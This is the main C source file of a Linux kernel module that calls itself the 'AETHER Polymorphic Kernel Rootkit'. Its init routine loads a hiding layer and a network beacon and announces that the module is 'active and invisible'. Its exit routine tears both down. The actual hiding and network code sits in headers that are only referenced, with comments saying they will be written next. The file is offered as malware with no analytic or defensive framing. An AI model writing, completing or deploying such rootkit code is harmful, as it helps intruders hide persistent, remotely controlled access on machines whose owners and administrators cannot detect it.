#include "utils.h"
#include "hide.h"      // Will be created next
#include "network.h"   // Will be created next

static int __init aether_init(void) {
    DPRINTK("AETHER v%s initializing...\n", AETHER_VERSION);

    // 1. Initialize Hiding Mechanisms
    if (hide_init() != 0) {
        printk(KERN_ERR "[AETHER] Failed to initialize hiding layer.\n");
        return -EIO;
    }
    DPRINTK("Hide layer initialized.\n");

    // 2. Initialize Network Beacon
    if (network_init() != 0) {
        printk(KERN_ERR "[AETHER] Failed to initialize network layer.\n");
        hide_cleanup(); // Rollback
        return -EIO;
    }
    DPRINTK("Network layer initialized.\n");

    DPRINTK("AETHER is now active and invisible.\n");
    return 0;
}

static void __exit aether_exit(void) {
    DPRINTK("AETHER shutting down...\n");
    
    // 1. Stop Network
    network_cleanup();
    
    // 2. Restore Hiding
    hide_cleanup();
    
    printk(KERN_INFO "[AETHER] Clean removal complete.\n");
}

module_init(aether_init);
module_exit(aether_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Aether Team");
MODULE_DESCRIPTION("Polymorphic Kernel Rootkit");
MODULE_VERSION(AETHER_VERSION);